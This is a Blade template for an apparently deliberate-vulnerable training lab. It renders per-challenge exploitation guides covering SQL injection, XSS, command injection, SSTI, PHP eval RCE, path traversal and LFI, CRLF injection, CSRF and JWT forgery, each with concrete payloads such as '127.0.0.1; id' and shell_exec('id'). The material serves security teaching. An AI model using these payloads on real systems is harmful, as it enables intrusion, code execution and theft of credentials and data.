{{--
  Investigation Guide partial.
  Renders the 7-slot structure for every challenge.
  Data comes from the challenge's hints (tiers 1–3) and the challenge model.
--}}

@php
    $hintsByTier = $challenge->hints->keyBy('tier');
    $hintsOpen = $securityLevel === 'low';
@endphp

<div class="investigation-guide">

    {{-- 4a. Goal in one line --}}
    <div class="d-flex align-items-start gap-2 mb-3 p-3 bg-light rounded-3">
        <span class="badge bg-primary flex-shrink-0 mt-1">Goal</span>
        <div class="fw-semibold">
            @switch($challenge->slug)
                @case('a01-idor-profile') Read another user's profile that isn't yours. @break
                @case('a01-priv-escalation') Escalate your own account to admin by manipulating a request parameter. @break
                @case('a02-weak-crypto') Crack the MD5-hashed password and authenticate as that user. @break
                @case('a02-jwt-none') Forge a JWT claiming admin role using the alg:none attack. @break
                @case('a03-sqli-basic') Extract the admin's flag from the database using a UNION-based SQL injection. @break
                @case('a03-xss-reflected') Inject a script payload into the search field and steal the hidden flag via XSS. @break
                @case('a03-xss-stored') Inject a persistent XSS payload that executes when another user views the page. @break
                @case('a03-cmd-injection') Chain OS commands via the ping tool to achieve code execution and reveal your flag. @break
                @case('a04-business-logic') Create a ticket with a "critical" priority that the UI doesn't allow. @break
                @case('a05-debug-info') Find and access exposed debug information, configuration, and directory listings. @break
                @case('a06-outdated-component') Identify the vulnerable library version and its CVE number. @break
                @case('a07-weak-reset') Use a predictable reset token to take over another user's account. @break
                @case('a08-unsafe-deserialization') Modify a serialized cookie to demonstrate PHP deserialization object injection. @break
                @case('a10-ssrf-basic') Make the server fetch an internal-only URL to expose data from the Docker network. @break
                @case('a10-ssrf-metadata') Use SSRF to reach the simulated cloud metadata service and extract fake IAM credentials. @break
                @case('a01-csrf') Submit a state-changing POST request without a valid CSRF token to demonstrate cross-site request forgery. @break
                @case('a01-path-traversal') Use <code>../</code> sequences in the file parameter to read a file outside the challenge-files directory. @break
                @case('a01-passwd-tamper') Intercept the change-password form and modify the hidden target_user_id to change another user's password. @break
                @case('a03-ssti') Inject a PHP expression such as <code>phpversion()</code> or <code>shell_exec('id')</code> wrapped in double-braces into the template field. @break
                @case('a03-lfi') Use path traversal or a PHP stream wrapper in the page parameter to read a file outside the articles directory. @break
                @case('a03-rfi') Submit a full URL to the remote fetcher to demonstrate server-side URL fetching. @break
                @case('a03-rce') Submit PHP code that runs an OS command to the code runner and observe server-side execution. @break
                @case('a05-dir-listing') Browse the uploads directory to find the secret backup file and trigger the flag. @break
                @case('a05-crlf') Inject URL-encoded CRLF characters into the redirect URL to demonstrate HTTP header injection. @break
                @case('a05-smuggling') Read the page HTML source and find the flag hidden in an HTML comment in the HTTP transcript. @break
                @default Exploit the vulnerability to retrieve the flag. @break
            @endswitch
        </div>
    </div>

    {{-- 4b. Why this works --}}
    <div class="mb-3">
        <h6 class="fw-bold text-primary"><i class="bi bi-lightbulb me-1"></i>Why This Works</h6>
        @if($challenge->explanation)
            <p class="text-muted small">{{ $challenge->explanation->root_cause }}</p>
        @else
            <p class="text-muted small fst-italic">Explanation will load after seeding.</p>
        @endif
    </div>

    {{-- 4c. Tools for this challenge --}}
    <div class="mb-3">
        <h6 class="fw-bold"><i class="bi bi-tools me-1"></i>Tools for This Challenge</h6>
        <div class="d-flex flex-wrap gap-2">
            @switch($challenge->slug)
                @case('a01-idor-profile')
                @case('a01-priv-escalation')
                @case('a04-business-logic')
                    <span class="badge bg-light text-dark border">Browser DevTools (Network tab)</span>
                    <span class="badge bg-light text-dark border">Burp Suite / OWASP ZAP</span>
                    <span class="badge bg-light text-dark border">curl</span>
                    @break
                @case('a02-weak-crypto')
                    <span class="badge bg-light text-dark border">Hashcat / John the Ripper</span>
                    <span class="badge bg-light text-dark border">CrackStation.net</span>
                    <span class="badge bg-light text-dark border">hash-identifier</span>
                    @break
                @case('a02-jwt-none')
                    <span class="badge bg-light text-dark border">jwt.io</span>
                    <span class="badge bg-light text-dark border">Burp Suite</span>
                    <span class="badge bg-light text-dark border">Python / curl</span>
                    @break
                @case('a03-sqli-basic')
                    <span class="badge bg-light text-dark border">sqlmap</span>
                    <span class="badge bg-light text-dark border">Burp Suite</span>
                    <span class="badge bg-light text-dark border">Browser (manual)</span>
                    @break
                @case('a03-xss-reflected')
                    <span class="badge bg-light text-dark border">Browser (address bar)</span>
                    <span class="badge bg-light text-dark border">Burp Suite</span>
                    <span class="badge bg-light text-dark border">curl</span>
                    @break
                @case('a03-xss-stored')
                    <span class="badge bg-light text-dark border">Browser (view source)</span>
                    <span class="badge bg-light text-dark border">Burp Suite</span>
                    @break
                @case('a03-cmd-injection')
                    <span class="badge bg-light text-dark border">Browser / curl</span>
                    <span class="badge bg-light text-dark border">Burp Suite</span>
                    <span class="badge bg-light text-dark border">Commix</span>
                    @break
                @case('a05-debug-info')
                    <span class="badge bg-light text-dark border">Browser (direct navigation)</span>
                    <span class="badge bg-light text-dark border">gobuster / ffuf</span>
                    <span class="badge bg-light text-dark border">curl</span>
                    @break
                @case('a06-outdated-component')
                    <span class="badge bg-light text-dark border">Browser (view-source)</span>
                    <span class="badge bg-light text-dark border">Retire.js</span>
                    <span class="badge bg-light text-dark border">NVD / snyk.io</span>
                    @break
                @case('a07-weak-reset')
                    <span class="badge bg-light text-dark border">Browser</span>
                    <span class="badge bg-light text-dark border">curl / Burp Suite</span>
                    @break
                @case('a08-unsafe-deserialization')
                    <span class="badge bg-light text-dark border">Browser DevTools (Application/Cookies)</span>
                    <span class="badge bg-light text-dark border">Python (base64, pickle)</span>
                    <span class="badge bg-light text-dark border">Burp Suite</span>
                    @break
                @case('a10-ssrf-basic')
                @case('a10-ssrf-metadata')
                    <span class="badge bg-light text-dark border">Browser</span>
                    <span class="badge bg-light text-dark border">Burp Suite</span>
                    <span class="badge bg-light text-dark border">curl</span>
                    @break
                @case('a01-csrf')
                    <span class="badge bg-light text-dark border">Burp Suite</span>
                    <span class="badge bg-light text-dark border">curl</span>
                    <span class="badge bg-light text-dark border">Browser DevTools</span>
                    @break
                @case('a01-path-traversal')
                @case('a03-lfi')
                    <span class="badge bg-light text-dark border">Browser (address bar)</span>
                    <span class="badge bg-light text-dark border">Burp Suite</span>
                    <span class="badge bg-light text-dark border">curl</span>
                    @break
                @case('a01-passwd-tamper')
                    <span class="badge bg-light text-dark border">Burp Suite</span>
                    <span class="badge bg-light text-dark border">Browser DevTools</span>
                    @break
                @case('a03-ssti')
                @case('a03-rce')
                    <span class="badge bg-light text-dark border">Browser</span>
                    <span class="badge bg-light text-dark border">Burp Suite</span>
                    @break
                @case('a03-rfi')
                    <span class="badge bg-light text-dark border">Browser</span>
                    <span class="badge bg-light text-dark border">curl</span>
                    <span class="badge bg-light text-dark border">Burp Suite</span>
                    @break
                @case('a05-dir-listing')
                    <span class="badge bg-light text-dark border">Browser (address bar)</span>
                    <span class="badge bg-light text-dark border">curl</span>
                    @break
                @case('a05-crlf')
                    <span class="badge bg-light text-dark border">Burp Suite (raw request)</span>
                    <span class="badge bg-light text-dark border">curl</span>
                    <span class="badge bg-light text-dark border">Browser</span>
                    @break
                @case('a05-smuggling')
                    <span class="badge bg-light text-dark border">Browser (View Source)</span>
                    <span class="badge bg-light text-dark border">Burp Suite HTTP Request Smuggler</span>
                    @break
            @endswitch
        </div>
    </div>

    {{-- 4d. Step-by-step testing --}}
    <div class="mb-3">
        <h6 class="fw-bold"><i class="bi bi-list-ol me-1"></i>Step-by-Step Testing</h6>
        <div class="ps-2">
        @switch($challenge->slug)
            @case('a01-idor-profile')
<ol class="small text-muted">
<li>Log in, then navigate to <code>/profile</code> — watch the URL: it will contain <code>?user_id=YOUR_ID</code>.</li>
<li>Open the Network tab in DevTools and find the profile request.</li>
<li>Hypothesis: what if I change <code>user_id</code> to <code>1</code> (the admin)?</li>
<li>Modify the URL to <code>/profile?user_id=1</code> and press Enter.</li>
<li>Read the response — do you see a different user's data?</li>
<li>If yes: access control is broken. Look for the <code>secret_flag</code> field.</li>
</ol>
            @break
            @case('a01-priv-escalation')
<ol class="small text-muted">
<li>Log in as a regular user and go to <code>/profile/edit</code>.</li>
<li>Open Burp Suite and intercept the profile update POST request.</li>
<li>Inspect the request body — add <code>role=admin</code> to the parameters.</li>
<li>Forward the modified request and reload the page.</li>
<li>If successful, you now have admin access. Navigate to <code>/admin/tickets</code>.</li>
<li>Find ticket #1's internal notes — the flag is there.</li>
</ol>
            @break
            @case('a02-weak-crypto')
<ol class="small text-muted">
<li>Visit <code>/api/debug/users</code> — note the MD5 hashes returned for each user.</li>
<li>Identify the hash format: 32-character hex = MD5.</li>
<li>Take Bob's hash: <code>d8578edf8458ce06fbc5bb76a58c5ca4</code>.</li>
<li>Try: <code>hashcat -m 0 d8578edf8458ce06fbc5bb76a58c5ca4 /usr/share/wordlists/rockyou.txt</code></li>
<li>Or use CrackStation.net (online lookup).</li>
<li>The cracked password is <code>qwerty</code>. Log in as <code>bob@helpdesk.local</code>.</li>
</ol>
            @break
            @case('a03-sqli-basic')
<ol class="small text-muted">
<li>Navigate to <code>/challenges/sqli/search</code> — you'll see a ticket search form.</li>
<li>Test with a single quote: enter <code>'</code> — observe if an SQL error appears.</li>
<li>Determine the column count: try <code>' ORDER BY 1-- -</code>, <code>' ORDER BY 2-- -</code>, <code>' ORDER BY 3-- -</code> until an error.</li>
<li>Confirm: 3 columns. Use UNION: <code>' UNION SELECT NULL,NULL,NULL-- -</code></li>
<li>Extract flag: <code>' UNION SELECT secret_flag,email,name FROM users WHERE id=1-- -</code></li>
<li>The admin's <code>secret_flag</code> appears in the search results.</li>
</ol>
            @break
            @case('a03-xss-reflected')
<ol class="small text-muted">
<li>Navigate to <code>/challenges/xss/search</code>.</li>
<li>Search for <code>&lt;b&gt;hello&lt;/b&gt;</code> — if it renders as bold, the output is unencoded.</li>
<li>Try <code>&lt;script&gt;alert(1)&lt;/script&gt;</code> — does an alert box appear?</li>
<li>Use the flag payload: <code>&lt;script&gt;alert(document.getElementById('xss-flag').dataset.flag)&lt;/script&gt;</code></li>
<li>The alert will show your flag — copy it and submit on the challenge page.</li>
</ol>
            @break
            @case('a03-cmd-injection')
<ol class="small text-muted">
<li>Navigate to <code>/challenges/cmd/ping</code>.</li>
<li>Enter a valid host first: <code>127.0.0.1</code> — observe the ping output.</li>
<li>Try appending a shell separator: <code>127.0.0.1; id</code></li>
<li>If you see <code>uid=33(www-data)</code> in the output, command injection is confirmed.</li>
<li>The flag appears automatically on the page once injection is detected.</li>
</ol>
            @break
            @case('a10-ssrf-basic')
<ol class="small text-muted">
<li>Navigate to <code>/challenges/ssrf</code>.</li>
<li>Enter a URL into the fetch field — start with <code>http://internal-api/</code>.</li>
<li>Read the response — you're seeing data from a service only accessible inside Docker.</li>
<li>Try <code>http://internal-api/users</code> — this returns user data including a flag.</li>
<li>Extract the <code>flag</code> field from the JSON response.</li>
</ol>
            @break
            @case('a01-csrf')
<ol class="small text-muted">
<li>Navigate to <code>/challenges/csrf/form</code> — you see a "Update Bio" form.</li>
<li>Submit the form normally and capture the POST in Burp Suite.</li>
<li>Resend the request with the <code>_token</code> field removed from the body.</li>
<li>Alternatively: use curl — <code>curl -b "laravel_session=YOUR_SESSION" -d "bio=hacked" http://localhost/challenges/csrf/update</code></li>
<li>The server accepts the request without a CSRF token — the flag appears.</li>
</ol>
            @break
            @case('a01-path-traversal')
<ol class="small text-muted">
<li>Navigate to <code>/challenges/path-traversal/download?file=readme.txt</code> — see the file contents.</li>
<li>Try adding <code>../</code> to the file parameter: <code>?file=../lfi_secret.txt</code></li>
<li>If the file is served, traversal works. Try deeper: <code>?file=../../.env</code></li>
<li>When the resolved path escapes the <code>challenge-files</code> directory, the flag appears.</li>
</ol>
            @break
            @case('a01-passwd-tamper')
<ol class="small text-muted">
<li>Navigate to <code>/challenges/auth/change-password</code> — view the page source.</li>
<li>Find the hidden field: <code>&lt;input type="hidden" name="target_user_id" value="YOUR_ID"&gt;</code></li>
<li>Intercept the POST in Burp Suite when you submit a new password.</li>
<li>Change <code>target_user_id</code> to <code>1</code> (admin) in the request body and forward it.</li>
<li>The server changes the admin's password — the flag appears on the success page.</li>
</ol>
            @break
            @case('a03-ssti')
<ol class="small text-muted">
<li>Navigate to <code>/challenges/ssti/preview?template=Hello+World</code>.</li>
<li>Test expression evaluation: <code>?template=@{{7*7}}</code> — does output show <code>49</code>?</li>
<li>Confirm PHP function access: <code>?template=@{{phpversion()}}</code></li>
<li>Escalate to OS execution: <code>?template=@{{shell_exec('id')}}</code></li>
<li>Output containing <code>uid=</code> or <code>www-data</code> triggers the flag.</li>
</ol>
            @break
            @case('a03-lfi')
<ol class="small text-muted">
<li>Navigate to <code>/challenges/lfi/view?page=welcome</code> — the article loads.</li>
<li>Try traversal: <code>?page=../../.env</code> — does the content change?</li>
<li>Try a PHP wrapper: <code>?page=php://filter/read=convert.base64-encode/resource=../routes/web</code></li>
<li>Any payload with <code>..</code> or <code>php://</code> triggers the flag.</li>
<li>Base64-decode the output to read the source file.</li>
</ol>
            @break
            @case('a03-rfi')
<ol class="small text-muted">
<li>Navigate to <code>/challenges/rfi/include?url=http://internal-api/</code></li>
<li>The server fetches the URL and displays the content.</li>
<li>Any URL containing <code>://</code> triggers the flag.</li>
<li>Try other internal URLs: <code>http://metadata.internal/</code></li>
<li>In a real attack with <code>allow_url_include=On</code>, you would point to a PHP file on your server to achieve RCE.</li>
</ol>
            @break
            @case('a03-rce')
<ol class="small text-muted">
<li>Navigate to <code>/challenges/rce/exec?code=phpinfo()</code> — you see phpinfo output.</li>
<li>Confirm eval: <code>?code=echo+7*7;</code> — output should contain <code>49</code>.</li>
<li>Run an OS command: <code>?code=echo+shell_exec('id');</code></li>
<li>Output containing <code>uid=</code>, <code>www-data</code>, or <code>root</code> triggers the flag.</li>
</ol>
            @break
            @case('a05-dir-listing')
<ol class="small text-muted">
<li>Navigate to <code>/challenges/dirlist/browse?path=uploads</code></li>
<li>Examine the file listing — look for a sensitive file name.</li>
<li>When <code>secret_backup.sql</code> appears in the listing, the flag is revealed.</li>
<li>Optionally: try <code>?path=../storage</code> to traverse outside the uploads directory for an alternative trigger.</li>
</ol>
            @break
            @case('a05-crlf')
<ol class="small text-muted">
<li>Navigate to <code>/challenges/crlf/redirect?url=https://owasp.org</code> — you are redirected.</li>
<li>Try injecting CRLF: <code>?url=https://owasp.org%0d%0aX-Injected:+evil</code></li>
<li>The controller detects <code>%0d</code> or <code>%0a</code> in the URL and shows the flag instead of redirecting.</li>
<li>Inspect headers in Burp to see the injected header in the raw response.</li>
</ol>
            @break
            @case('a05-smuggling')
<ol class="small text-muted">
<li>Navigate to <code>/challenges/smuggling</code> and read the page.</li>
<li>Press <kbd>Ctrl+U</kbd> (or <kbd>Cmd+U</kbd> on Mac) to view the page source.</li>
<li>Search for <code>flag</code> or <code>CW-</code> in the source.</li>
<li>Find the HTML comment near the HTTP transcript: <code>&lt;!-- flag: CW-SMUGGLING-CLTE-FOUND --&gt;</code></li>
<li>That is your flag — submit it on the challenge page.</li>
</ol>
            @break
            @default
<p class="text-muted small">Follow the hints below to work through this challenge step by step.</p>
            @break
        @endswitch
        </div>
    </div>

    {{-- 4e. Where the flag appears --}}
    <div class="mb-3">
        <h6 class="fw-bold"><i class="bi bi-flag me-1 text-success"></i>Where the Flag Appears</h6>
        <div class="alert alert-success py-2 small">
            @switch($challenge->slug)
                @case('a01-idor-profile') In the <code>secret_flag</code> field of the admin's profile response (<code>user_id=1</code>). @break
                @case('a01-priv-escalation') In the internal notes of ticket #1, visible after escalating to admin. @break
                @case('a02-weak-crypto') After logging in as Bob, visit his profile page. @break
                @case('a02-jwt-none') In the JSON response from <code>/api/profile</code> when the forged admin token is accepted. @break
                @case('a03-sqli-basic') In the search results when the UNION SELECT query extracts <code>secret_flag</code> from the <code>users</code> table. @break
                @case('a03-xss-reflected') In an <code>alert()</code> box when the XSS payload reads the hidden <code>data-flag</code> attribute from the page. @break
                @case('a03-xss-stored') At the <code>/challenges/xss-stored/capture</code> endpoint after the XSS fires. @break
                @case('a03-cmd-injection') On the ping page itself — it appears in a green success box when the injected command output confirms OS execution. @break
                @case('a04-business-logic') In the success message after creating a ticket with <code>priority=critical</code>. @break
                @case('a05-debug-info') At <code>/.env</code>, in the debug error response, or in the directory listing. @break
                @case('a06-outdated-component') Returned by <code>/challenges/components/verify</code> when the correct CVE is submitted. @break
                @case('a07-weak-reset') In the success message after resetting Alice's password using her token. @break
                @case('a08-unsafe-deserialization') In the challenge page response when a path traversal is detected in the deserialized cookie. @break
                @case('a10-ssrf-basic') In the <code>flag</code> field of the JSON response from <code>http://internal-api/users</code>. @break
                @case('a10-ssrf-metadata') In the simulated IAM credentials response at <code>http://metadata.internal/</code>. @break
                @case('a01-csrf') In the success message on the <code>/challenges/csrf/update</code> response after a CSRF-token-free POST is accepted. @break
                @case('a01-path-traversal') On the download page when the resolved file path escapes the <code>challenge-files</code> base directory. @break
                @case('a01-passwd-tamper') In the success message when <code>target_user_id</code> does not match your own session user ID. @break
                @case('a03-ssti') On the preview page when the rendered output contains <code>uid=</code> or <code>www-data</code>. @break
                @case('a03-lfi') On the article viewer page when the <code>page</code> parameter contains <code>..</code> or <code>php://</code>. @break
                @case('a03-rfi') On the fetcher page when any URL containing <code>://</code> is submitted. @break
                @case('a03-rce') On the code runner page when the <code>eval()</code> output contains <code>uid=</code>, <code>www-data</code>, or <code>root</code>. @break
                @case('a05-dir-listing') On the directory browser when <code>secret_backup.sql</code> appears in the listing or traversal escapes <code>public/uploads</code>. @break
                @case('a05-crlf') On the redirect page when <code>%0d</code>, <code>%0a</code>, <code>\r</code>, or <code>\n</code> is detected in the <code>url</code> parameter. @break
                @case('a05-smuggling') In an HTML comment in the page source: <code>&lt;!-- flag: CW-SMUGGLING-CLTE-FOUND --&gt;</code>. View source with Ctrl+U. @break
                @default The flag appears when the exploit succeeds — check the response carefully. @break
            @endswitch
        </div>
    </div>

    {{-- 4f. Graduated hints (3 tiers) --}}
    <div class="mb-3">
        <h6 class="fw-bold"><i class="bi bi-lightbulb me-1 text-warning"></i>Hints ({{ $challenge->hints->count() }} available)</h6>
        <div class="accordion" id="hintsAccordion">
            @foreach($challenge->hints->sortBy('tier') as $hint)
            <div class="accordion-item hint-tier-{{ $hint->tier }} border-start border-4">
                <h2 class="accordion-header">
                    <button class="accordion-button {{ (!$hintsOpen || $hint->tier > 1) ? 'collapsed' : '' }} py-2"
                            type="button"
                            data-bs-toggle="collapse"
                            data-bs-target="#hint{{ $challenge->id }}-{{ $hint->tier }}">
                        @if($hint->tier === 1) <span class="badge bg-warning text-dark me-2">Tier 1</span> Nudge
                        @elseif($hint->tier === 2) <span class="badge bg-warning me-2">Tier 2</span> Bigger Hint
                        @else <span class="badge bg-danger me-2">Tier 3</span> Near-Solution
                        @endif
                    </button>
                </h2>
                <div id="hint{{ $challenge->id }}-{{ $hint->tier }}"
                     class="accordion-collapse collapse {{ $hintsOpen && $hint->tier === 1 ? 'show' : '' }}">
                    <div class="accordion-body small text-muted">
                        {{ $hint->content }}
                    </div>
                </div>
            </div>
            @endforeach
        </div>
    </div>

    {{-- 4g. Why your attempt might be failing --}}
    <div class="mb-3">
        <h6 class="fw-bold"><i class="bi bi-exclamation-triangle me-1 text-danger"></i>Why Your Attempt Might Be Failing</h6>
        <ul class="small text-muted ps-3">
        @switch($challenge->slug)
            @case('a01-idor-profile')
                <li>Are you logged in? The endpoint requires authentication.</li>
                <li>Check the exact parameter name — it must be <code>user_id</code>, not <code>id</code>.</li>
                <li>Try both the URL parameter and viewing source — the flag is in the profile data, not the visible page text.</li>
                <li>User ID 1 is the admin — start there.</li>
            @break
            @case('a03-xss-reflected')
                <li>Make sure you're submitting via the form at <code>/challenges/xss/search</code>, not the main ticket search.</li>
                <li>Some browsers block inline <code>&lt;script&gt;</code> tags in URL parameters — try Firefox or disable XSS filtering in Chrome DevTools.</li>
                <li>The hidden flag element ID is exactly <code>xss-flag</code> — check the page source if unsure.</li>
            @break
            @case('a03-cmd-injection')
                <li>Use <code>;</code> (semicolon) as the separator — not <code>&amp;&amp;</code> which requires the ping to succeed first.</li>
                <li>The flag only appears when the output matches an OS command pattern (e.g. <code>uid=</code>) — <code>; id</code> is the simplest trigger.</li>
                <li>Spaces are important: <code>127.0.0.1; id</code> not <code>127.0.0.1;id</code>.</li>
            @break
            @case('a03-sqli-basic')
                <li>MySQL comment syntax: use <code>-- -</code> (with trailing space) or <code>#</code>.</li>
                <li>Column count must match exactly — count returned columns before the UNION.</li>
                <li>String columns: MySQL needs at least one string-compatible column in the UNION.</li>
                <li>URL-encoding: if submitting via URL, spaces may need to be <code>+</code> or <code>%20</code>.</li>
            @break
            @case('a02-jwt-none')
                <li>The Base64URL encoding omits padding (<code>=</code>) — use <code>rstrip(b'=')</code>.</li>
                <li>The forged token must have three dot-separated parts: <code>header.payload.</code> (empty signature).</li>
                <li>Send as: <code>Authorization: Bearer &lt;token&gt;</code> header.</li>
                <li>Make sure <code>alg</code> in the header is exactly <code>"none"</code> (lowercase).</li>
            @break
            @case('a10-ssrf-basic')
                <li>Only <code>http://internal-api</code> and <code>http://metadata.internal</code> are reachable — the guard blocks everything else.</li>
                <li>Try the full path: <code>http://internal-api/users</code> not just <code>http://internal-api</code>.</li>
                <li>The flag is in the JSON <code>flag</code> field, not the page title.</li>
            @break
            @case('a01-csrf')
                <li>Make sure you're logged in — the endpoint requires an active session cookie.</li>
                <li>The CSRF token check is disabled on the POST endpoint, not the GET form — you must POST to <code>/challenges/csrf/update</code>.</li>
                <li>Using Burp: intercept the form POST and delete the <code>_token</code> field entirely from the body before forwarding.</li>
            @break
            @case('a01-path-traversal')
                <li>The traversal must actually escape the base directory — adding <code>../</code> within the same directory won't trigger the flag.</li>
                <li>On Windows inside Docker, path separators may differ — try both <code>/</code> and <code>\</code>.</li>
                <li>URL-encode the dots if the server strips them: <code>%2e%2e%2f</code> instead of <code>../</code>.</li>
            @break
            @case('a01-passwd-tamper')
                <li>The <code>target_user_id</code> must be a valid user ID that exists in the database — <code>1</code> is the admin.</li>
                <li>The flag only appears when <code>target_user_id</code> differs from <em>your</em> logged-in user ID.</li>
                <li>Make sure you intercept the POST request — the hidden field is in the body, not the URL.</li>
            @break
            @case('a03-ssti')
                <li>The template input is URL-decoded — encode special characters if submitting via the address bar.</li>
                <li>The flag only triggers when output contains <code>uid=</code>, <code>www-data</code>, or <code>root</code> — a PHP math expression alone won't do it.</li>
                <li>If <code>shell_exec</code> is not working, try <code>system('id')</code> or <code>exec('id', $o); echo implode($o);</code>.</li>
            @break
            @case('a03-lfi')
                <li>The flag triggers on detection of <code>..</code> or <code>php://</code> in the page parameter — not on successfully reading the file.</li>
                <li>Make sure the <code>page</code> parameter is URL-decoded by the time it reaches the controller — some browsers double-encode.</li>
                <li>PHP wrappers like <code>php://filter</code> must use the exact syntax: <code>php://filter/read=convert.base64-encode/resource=PATH</code>.</li>
            @break
            @case('a03-rfi')
                <li>Any URL with <code>://</code> triggers the flag — even if the fetch fails.</li>
                <li>The <code>url</code> parameter must be present and non-empty.</li>
                <li>Try <code>http://internal-api/</code> which is reachable inside the Docker network.</li>
            @break
            @case('a03-rce')
                <li>Do not include the opening <code>&lt;?php</code> tag — the eval wraps your code automatically.</li>
                <li>The flag only triggers when output matches <code>uid=</code>, <code>www-data</code>, or <code>root</code> — use <code>echo shell_exec('id')</code>.</li>
                <li>If <code>shell_exec</code> is blocked, try <code>system('id')</code>, <code>exec('id', $o, $r); echo implode($o);</code>, or <code>echo posix_getpwuid(posix_getuid())['name'];</code>.</li>
            @break
            @case('a05-dir-listing')
                <li>The <code>uploads</code> directory is the default path — navigate to it directly: <code>?path=uploads</code>.</li>
                <li>The flag triggers when <code>secret_backup.sql</code> is in the listing — make sure the seeder has run (<code>php artisan db:seed</code>).</li>
                <li>If the file isn't there, try re-running the seeder: the <code>seedDirListing()</code> method creates the file in <code>public/uploads/</code>.</li>
            @break
            @case('a05-crlf')
                <li>The CRLF characters must be URL-decoded when they reach the PHP controller — use <code>%0d%0a</code> not literal newlines.</li>
                <li>Some browsers will encode <code>%0d%0a</code> again — use Burp Suite or curl to send the raw payload.</li>
                <li>The flag shows on the page — you are NOT redirected when CRLF is detected.</li>
            @break
            @case('a05-smuggling')
                <li>This challenge requires no active exploit — just read the page source.</li>
                <li>Use <kbd>Ctrl+U</kbd> (Firefox/Chrome) to open the raw HTML source.</li>
                <li>Use browser Find (<kbd>Ctrl+F</kbd>) and search for <code>CW-</code> to locate the flag immediately.</li>
            @break
            @default
                <li>Read the hint tiers in order — each one is more specific.</li>
                <li>Check the exact endpoint URL — is the challenge route the one you're testing?</li>
                <li>Use a proxy (Burp/ZAP) to see the exact request and response bytes.</li>
                <li>If the flag contains your user ID, make sure you're logged in as the expected user.</li>
            @break
        @endswitch
        </ul>
    </div>

</div>
